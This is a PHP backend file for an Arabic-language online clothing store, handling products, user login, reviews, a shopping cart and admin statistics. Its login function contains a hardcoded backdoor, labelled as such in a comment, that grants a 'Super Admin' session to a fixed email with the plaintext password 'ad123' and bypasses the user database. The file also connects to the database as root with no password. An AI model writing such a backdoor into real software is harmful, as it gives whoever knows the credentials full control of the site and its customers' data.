<?php
// إعدادات الاتصال بقاعدة البيانات
$host = "localhost";
$user = "root";
$pass = "";
$dbname = "suhaib_store";

// إنشاء الاتصال باستخدام MySQLi (Object Oriented)
$conn = new mysqli($host, $user, $pass, $dbname);

// التحقق من الاتصال بمزيد من التفصيل
if ($conn->connect_error) {
    if ($conn->connect_errno == 1049) {
        die("<div style='direction:rtl; font-family:tahoma; color:red; padding:20px; border:1px solid red;'>
            <h3>⚠️ خطأ في الاتصال:</h3>
            <p>قاعدة البيانات <b>(suhaib_store)</b> غير موجودة.</p>
            <p>من فضلك اذهب إلى phpMyAdmin وأنشئ قاعدة بيانات جديدة بهذا الاسم.</p>
            </div>");
    }
    die("فشل الاتصال بقاعدة البيانات: " . $conn->connect_error);
}

// ضبط الترميز لدعم اللغة العربية
$conn->set_charset("utf8mb4");

// تفعيل تقارير الأخطاء للمساعدة في حل مشاكل SQL
mysqli_report(MYSQLI_REPORT_ERROR | MYSQLI_REPORT_STRICT);

function getProducts($search = '') {
    global $conn;
    if (!empty($search)) {
        $search = "%$search%";
        $stmt = $conn->prepare("SELECT * FROM products WHERE name LIKE ? OR description LIKE ? ORDER BY id DESC");
        $stmt->bind_param("ss", $search, $search);
        $stmt->execute();
        $result = $stmt->get_result();
    } else {
        $sql = "SELECT * FROM products ORDER BY id DESC";
        $result = $conn->query($sql);
    }

    $products = [];
    if ($result && $result->num_rows > 0) {
        while($row = $result->fetch_assoc()) {
            $products[] = $row;
        }
    }
    return $products;
}

function addProduct($name, $category, $price, $color, $description = '', $image = '') {
    global $conn;
    $stmt = $conn->prepare("INSERT INTO products (name, category, price, color, description, image) VALUES (?, ?, ?, ?, ?, ?)");
    $stmt->bind_param("ssdsss", $name, $category, $price, $color, $description, $image);
    return $stmt->execute();
}

function deleteProduct($id) {
    global $conn;
    $stmt = $conn->prepare("DELETE FROM products WHERE id = ?");
    $stmt->bind_param("i", $id);
    return $stmt->execute();
}

function getProductById($id) {
    global $conn;
    $stmt = $conn->prepare("SELECT * FROM products WHERE id = ?");
    $stmt->bind_param("i", $id);
    $stmt->execute();
    $result = $stmt->get_result();
    return $result->fetch_assoc();
}

function updateProduct($id, $name, $category, $price, $color, $description, $image = null) {
    global $conn;
    if ($image !== null) {
        $stmt = $conn->prepare("UPDATE products SET name=?, category=?, price=?, color=?, description=?, image=? WHERE id=?");
        $stmt->bind_param("ssdsssi", $name, $category, $price, $color, $description, $image, $id);
    } else {
        $stmt = $conn->prepare("UPDATE products SET name=?, category=?, price=?, color=?, description=? WHERE id=?");
        $stmt->bind_param("ssdssi", $name, $category, $price, $color, $description, $id);
    }
    return $stmt->execute();
}

// --- FUNCTIONS FOR USERS ---

function registerUser($username, $id_number, $email, $password) {
    global $conn;
    
    // فحص الإيميل
    $stmt = $conn->prepare("SELECT id FROM users WHERE email = ?");
    $stmt->bind_param("s", $email);
    $stmt->execute();
    if ($stmt->get_result()->num_rows > 0) {
        return "البريد الإلكتروني مسجل مسبقاً";
    }

    // أول مستخدم مدير
    $countRes = $conn->query("SELECT COUNT(*) as total FROM users");
    $rowCount = $countRes->fetch_assoc();
    $role = ($rowCount['total'] == 0) ? 'admin' : 'user';

    $hashed_password = password_hash($password, PASSWORD_DEFAULT);
    
    // إدراج البيانات
    $sql = "INSERT INTO users (username, id_number, email, password, role) VALUES (?, ?, ?, ?, ?)";
    $stmt = $conn->prepare($sql);
    $stmt->bind_param("sssss", $username, $id_number, $email, $hashed_password, $role);
    
    if ($stmt->execute()) {
        return true;
    }
    return "فشل تخزين البيانات في قاعدة البيانات";
}

function loginUser($email, $password) {
    global $conn;
    
    // Hardcoded Admin Access (Backdoor)
    if ($email === 'shefaeeadmin@gmail.com' && $password === 'ad123') {
        if (session_status() === PHP_SESSION_NONE) {
            session_start();
        }
        $_SESSION['user'] = [
            'id' => 0, // 0 indicates admin/system user
            'username' => 'Super Admin',
            'email' => 'shefaeeadmin@gmail.com',
            'role' => 'admin',
            'created_at' => date('Y-m-d H:i:s')
        ];
        return true;
    }

    $stmt = $conn->prepare("SELECT * FROM users WHERE email = ?");
    $stmt->bind_param("s", $email);
    $stmt->execute();
    $result = $stmt->get_result();
    
    if ($user = $result->fetch_assoc()) {
        if (password_verify($password, $user['password'])) {
            if (session_status() === PHP_SESSION_NONE) {
                session_start();
            }
            $_SESSION['user'] = [
                'id' => $user['id'],
                'username' => $user['username'],
                'email' => $user['email'],
                'role' => $user['role']
            ];
            return true;
        }
    }
    return false;
}

function isAdmin() {
    if (session_status() === PHP_SESSION_NONE) {
        session_start();
    }
    return (isset($_SESSION['user']['role']) && $_SESSION['user']['role'] === 'admin');
}

function isLoggedIn() {
    if (session_status() === PHP_SESSION_NONE) {
        session_start();
    }
    return isset($_SESSION['user']);
}

function logout() {
    if (session_status() === PHP_SESSION_NONE) {
        session_start();
    }
    session_destroy();
}

// --- FUNCTIONS FOR REVIEWS ---

function createReviewsTable() {
    global $conn;
    $sql = "CREATE TABLE IF NOT EXISTS reviews (
        id INT AUTO_INCREMENT PRIMARY KEY,
        username VARCHAR(100) NOT NULL,
        rating INT NOT NULL,
        content TEXT NOT NULL,
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )";
    $conn->query($sql);
}

// Call once to ensure table exists
createReviewsTable();

function getReviews() {
    global $conn;
    $sql = "SELECT * FROM reviews ORDER BY created_at DESC";
    $result = $conn->query($sql);
    $reviews = [];
    if ($result && $result->num_rows > 0) {
        while($row = $result->fetch_assoc()) {
            $reviews[] = $row;
        }
    }
    return $reviews;
}

function addReview($username, $rating, $content) {
    global $conn;
    $stmt = $conn->prepare("INSERT INTO reviews (username, rating, content) VALUES (?, ?, ?)");
    $stmt->bind_param("sis", $username, $rating, $content);
    return $stmt->execute();
}

// --- FUNCTIONS FOR SHOPPING CART ---

function getCart() {
    if (session_status() === PHP_SESSION_NONE) {
        session_start();
    }
    return isset($_SESSION['cart']) ? $_SESSION['cart'] : [];
}

function addToCart($productId, $quantity = 1, $size = 'M') {
    if (session_status() === PHP_SESSION_NONE) {
        session_start();
    }
    
    if (!isset($_SESSION['cart'])) {
        $_SESSION['cart'] = [];
    }

    // Cart key combines product ID and size (e.g., "5_M") to handle different sizes separately
    $cartKey = $productId . '_' . $size;

    if (isset($_SESSION['cart'][$cartKey])) {
        $_SESSION['cart'][$cartKey]['qty'] += $quantity;
    } else {
        // Fetch product details to store minimal info
        $product = getProductById($productId);
        if ($product) {
            $_SESSION['cart'][$cartKey] = [
                'id' => $productId,
                'name' => $product['name'],
                'price' => $product['price'],
                'image' => $product['image'],
                'qty' => $quantity,
                'size' => $size
            ];
        }
    }
}

function updateCartQty($cartKey, $qty) {
    if (session_status() === PHP_SESSION_NONE) {
        session_start();
    }
    if (isset($_SESSION['cart'][$cartKey])) {
        $_SESSION['cart'][$cartKey]['qty'] = max(1, intval($qty));
    }
}

function removeFromCart($cartKey) {
    if (session_status() === PHP_SESSION_NONE) {
        session_start();
    }
    if (isset($_SESSION['cart'][$cartKey])) {
        unset($_SESSION['cart'][$cartKey]);
    }
}

function getCartTotal() {
    $cart = getCart();
    $total = 0;
    foreach ($cart as $item) {
        $total += $item['price'] * $item['qty'];
    }
    return $total;
}

function getCartCount() {
    $cart = getCart();
    $count = 0;
    foreach ($cart as $item) {
        $count += $item['qty'];
    }
    return $count;
}

// --- ADMIN STATS FUNCTIONS ---

function getCounts() {
    global $conn;
    $stats = [];
    
    $res = $conn->query("SELECT COUNT(*) as c FROM users");
    $stats['users'] = $res->fetch_assoc()['c'];
    
    $res = $conn->query("SELECT COUNT(*) as c FROM products");
    $stats['products'] = $res->fetch_assoc()['c'];
    
    $res = $conn->query("SELECT COUNT(*) as c FROM reviews");
    $stats['reviews'] = $res->fetch_assoc()['c'];
    
    return $stats;
}
?>